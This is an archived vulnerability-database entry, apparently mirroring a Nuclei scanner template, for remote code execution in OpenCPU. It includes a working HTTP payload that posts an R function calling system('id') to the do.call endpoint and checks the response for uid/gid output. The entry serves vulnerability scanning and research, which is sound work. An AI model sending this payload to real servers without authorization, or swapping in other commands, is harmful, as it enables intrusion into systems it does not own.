---
title: 'opencpu-rce: OpenCPU - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: OpenCPU
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/opencpu/opencpu-rce.yaml
biupoc_url: https://poc.biu.life/ti/YBUcJ33rnBuGJS4ylHSJuUQN6eL2OZ4_t6Z3-12-YQ7ey3ziueYvnQdqVxJIUXaMYD4pcv05_Jhnxpgx3qJg4Nf6
references:
- https://s4e.io/tools/opencpu-remote-code-execution
- https://medium.com/@srilakivarma/how-i-found-rce-vulnerability-in-an-api-endpoint-7cd02d77a239
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/topics/remote-code-execution
- https://www.exploit-db.com/exploits/49803
---

# opencpu-rce: OpenCPU - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YBUcJ33rnBuGJS4ylHSJuUQN6eL2OZ4_t6Z3-12-YQ7ey3ziueYvnQdqVxJIUXaMYD4pcv05_Jhnxpgx3qJg4Nf6) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：OpenCPU
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Check for remote code execution via OpenCPU was conducted.

## PoC

```yaml
id: opencpu-rce

info:
  name: OpenCPU - Remote Code Execution
  author: wa1tf0rme
  severity: critical
  description: |
    Check for remote code execution via OpenCPU was conducted.
  reference:
    - https://pulsesecurity.co.nz/articles/R-Shells
    - https://github.com/opencpu/opencpu/
  classification:
    cwe-id: CWE-78,CWE-95
  metadata:
    max-request: 1
  tags: rce,opencpu,oss,vuln

http:
  - method: POST
    path:
      - "{{BaseURL}}/ocpu/library/base/R/do.call/json"

    body: |
      what=function(x){  return(system(paste('id'), intern %3d T))}&args={}

    headers:
      Content-Type: application/x-www-form-urlencoded
    max-redirects: 2
    redirects: true

    matchers-condition: and
    matchers:
      - type: word
        words:
          - uid=
          - gid=
        condition: and

      - type: status
        status:
          - 201

    extractors:
      - type: regex
        group: 1
        regex:
          - \(([a-z-]+)\)
# digest: 490a0046304402202435017bdf99576a7d5f83b2e9429495f563a2f79ce59cf9676d40df6280e02602201b99485e755976502dc07cabd062f2a2399071c55b404a86b749a428d2f41c2a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_opencpu-rce-opencpu-remote-code-execution.yaml`](../../pocs/2025/2025_opencpu-rce-opencpu-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/opencpu/opencpu-rce.yaml
- https://s4e.io/tools/opencpu-remote-code-execution
- https://medium.com/@srilakivarma/how-i-found-rce-vulnerability-in-an-api-endpoint-7cd02d77a239
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/topics/remote-code-execution
- https://www.exploit-db.com/exploits/49803
